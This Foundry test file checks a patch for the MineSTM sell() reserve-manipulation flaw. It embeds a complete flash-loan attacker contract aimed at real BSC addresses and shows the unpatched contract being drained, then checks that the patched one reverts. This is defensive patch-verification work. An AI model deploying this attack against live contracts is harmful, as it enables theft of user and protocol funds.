// SPDX-License-Identifier: UNLICENSED
pragma solidity ^0.8.10;

import "forge-std/Test.sol";
import "./../interface.sol";

// Patch verification for the MineSTM (June 2024) sell() reserve manipulation.
//
// The fix (patch/fix.diff): sell() also reads blockTimestampLast from the pair and
// reverts if the pool's reserves were updated in the current block, so the STM reserve
// it divides by cannot be crashed earlier in the same transaction. The patched runtime
// in patch/runtime/<address>.hex is the patched source (patch/src/MineSTM.sol) compiled
// with the on-chain contract's exact compiler settings; it is built by crypto-training's
// scripts/build-poc-patch.mjs and is the same code the EVM Playground runs in
// "Patched" mode.
//
// Run: _shared/run_poc.sh 2024-06-MineSTM_exp --match-path test/MineSTM_patch.sol -vv

interface IMineSTMPatched {
    function updateAllowance() external;
    function sell(uint256) external;
}

Uni_Pair_V3 constant BUSDT_USDC = Uni_Pair_V3(0x92b7807bF19b7DDdf89b706143896d05228f3121);
IERC20 constant BUSDT = IERC20(0x55d398326f99059fF775485246999027B3197955);
IERC20 constant STM = IERC20(0xBd0DF7D2383B1aC64afeAfdd298E640EfD9864e0);
Uni_Pair_V2 constant BUSDT_STM = Uni_Pair_V2(0x2E45AEf311706e12D48552d0DaA8D9b8fb764B1C);
Uni_Router_V2 constant ROUTER = Uni_Router_V2(0x0ff0eBC65deEe10ba34fd81AfB6b95527be46702);
address constant MINESTM_ADDR = 0xb7D0A1aDaFA3e9e8D8e244C20B6277Bee17a09b6;
IMineSTMPatched constant MINESTM = IMineSTMPatched(MINESTM_ADDR);

/// The DeFiHackLabs attack from test/MineSTM_exp.sol, moved into its own contract so it
/// can run against both versions (same calls, same amounts).
contract MineSTMAttacker {
    uint256 constant flashBUSDTAmount = 50_000 ether;

    function run() external {
        BUSDT_USDC.flash(address(this), flashBUSDTAmount, 0, abi.encodePacked(uint256(1)));
    }

    function pancakeV3FlashCallback(uint256, uint256, bytes calldata) external {
        BUSDT_STM.sync();
        BUSDT.approve(address(ROUTER), flashBUSDTAmount);

        address[] memory path = new address[](2);
        path[0] = address(BUSDT);
        path[1] = address(STM);
        ROUTER.swapExactTokensForTokensSupportingFeeOnTransferTokens(
            flashBUSDTAmount, 0, path, address(this), block.timestamp
        );

        STM.approve(MINESTM_ADDR, type(uint256).max);
        MINESTM.updateAllowance();
        MINESTM.sell(81);
        MINESTM.sell(7);

        BUSDT.transfer(msg.sender, flashBUSDTAmount * 10_001 / 10_000);
    }
}

contract MineSTMPatchTest is Test {
    string constant PATCHED_RUNTIME = "patch/runtime/0xb7d0a1adafa3e9e8d8e244c20b6277bee17a09b6.hex";

    function setUp() public {
        vm.createSelectFork("http://127.0.0.1:8546", 39_383_150 - 1);
        vm.label(MINESTM_ADDR, "MineSTM");
        vm.label(address(BUSDT_STM), "BUSDT/STM pair");
    }

    function _applyPatch() internal {
        vm.etch(MINESTM_ADDR, vm.parseBytes(vm.trim(vm.readFile(PATCHED_RUNTIME))));
    }

    function _lp() internal view returns (uint256) {
        return BUSDT_STM.balanceOf(MINESTM_ADDR);
    }

    /// Control: the unpatched MineSTM is drained (same attack, same fork block).
    function test_vulnerable_exploitDrainsProtocolLP() public {
        uint256 lpBefore = _lp();
        MineSTMAttacker attacker = new MineSTMAttacker();
        attacker.run();
        uint256 profit = BUSDT.balanceOf(address(attacker));
        emit log_named_decimal_uint("vulnerable: attacker BUSDT profit", profit, 18);
        emit log_named_uint("vulnerable: MineSTM LP before", lpBefore);
        emit log_named_uint("vulnerable: MineSTM LP after", _lp());
        assertGt(profit, 13_000 ether, "vulnerable MineSTM should be drained");
        assertLt(_lp(), lpBefore / 10, "MineSTM loses most of its LP");
    }

    /// The patched contract: the same attack reverts in sell(81); MineSTM keeps its LP.
    function test_patched_exploitBlocked() public {
        _applyPatch();
        uint256 lpBefore = _lp();
        (uint112 r0Before, uint112 r1Before,) = BUSDT_STM.getReserves();
        MineSTMAttacker attacker = new MineSTMAttacker();

        vm.expectRevert(bytes("MineSTM: pool moved this block"));
        attacker.run();

        (uint112 r0After, uint112 r1After,) = BUSDT_STM.getReserves();
        emit log_named_decimal_uint("patched: attacker BUSDT", BUSDT.balanceOf(address(attacker)), 18);
        emit log_named_uint("patched: MineSTM LP before", lpBefore);
        emit log_named_uint("patched: MineSTM LP after", _lp());
        assertEq(BUSDT.balanceOf(address(attacker)), 0, "attacker gains nothing");
        assertEq(_lp(), lpBefore, "MineSTM keeps all of its LP");
        assertEq(r0After, r0Before, "pool BUSDT reserve unchanged");
        assertEq(r1After, r1Before, "pool STM reserve unchanged");
    }

    /// The patch keeps sell() working for an honest seller in a block where nobody has
    /// moved the pool: the LP burned and the BUSDT paid follow the formula at the
    /// untouched reserves. A second sell in the same block is refused; the next block works.
    function test_patched_sellStillWorksAtUntouchedReserves() public {
        _applyPatch();
        MINESTM.updateAllowance(); // the router needs MineSTM's LP allowance, as before
        vm.roll(block.number + 1);
        vm.warp(block.timestamp + 3);

        address alice = makeAddr("alice");
        deal(address(STM), alice, 20);
        vm.prank(alice);
        STM.approve(MINESTM_ADDR, type(uint256).max);

        (uint112 r0, uint112 r1, uint32 last) = BUSDT_STM.getReserves();
        assertLt(uint256(last), block.timestamp, "pool untouched in this block");
        uint256 ts = BUSDT_STM.totalSupply();
        uint256 expectedLp = 10 * ts / (2 * uint256(r1));
        uint256 lpBefore = _lp();

        vm.prank(alice);
        MINESTM.sell(10);

        uint256 got = BUSDT.balanceOf(alice);
        emit log_named_uint("honest: STM reserve r1", r1);
        emit log_named_decimal_uint("honest: BUSDT reserve r0", r0, 18);
        emit log_named_uint("honest: LP burned", lpBefore - _lp());
        emit log_named_decimal_uint("honest: BUSDT received for 10 wei STM", got, 18);
        assertEq(lpBefore - _lp(), expectedLp, "LP burned per the sell() formula");
        assertGt(got, 0, "seller is paid");
        // Paid at the untouched reserves: at most half the pool's BUSDT per STM sold (10/193/2).
        assertLe(got, uint256(r0) * 10 / (2 * uint256(r1)) + 1, "no more than fair value");

        // The seller's own removeLiquidity moved the pool: a second sell this block is refused.
        vm.prank(alice);
        vm.expectRevert(bytes("MineSTM: pool moved this block"));
        MINESTM.sell(5);

        // Next block it works again.
        vm.roll(block.number + 1);
        vm.warp(block.timestamp + 3);
        vm.prank(alice);
        MINESTM.sell(5);
        assertGt(BUSDT.balanceOf(alice), got, "second sale paid in the next block");
    }
}
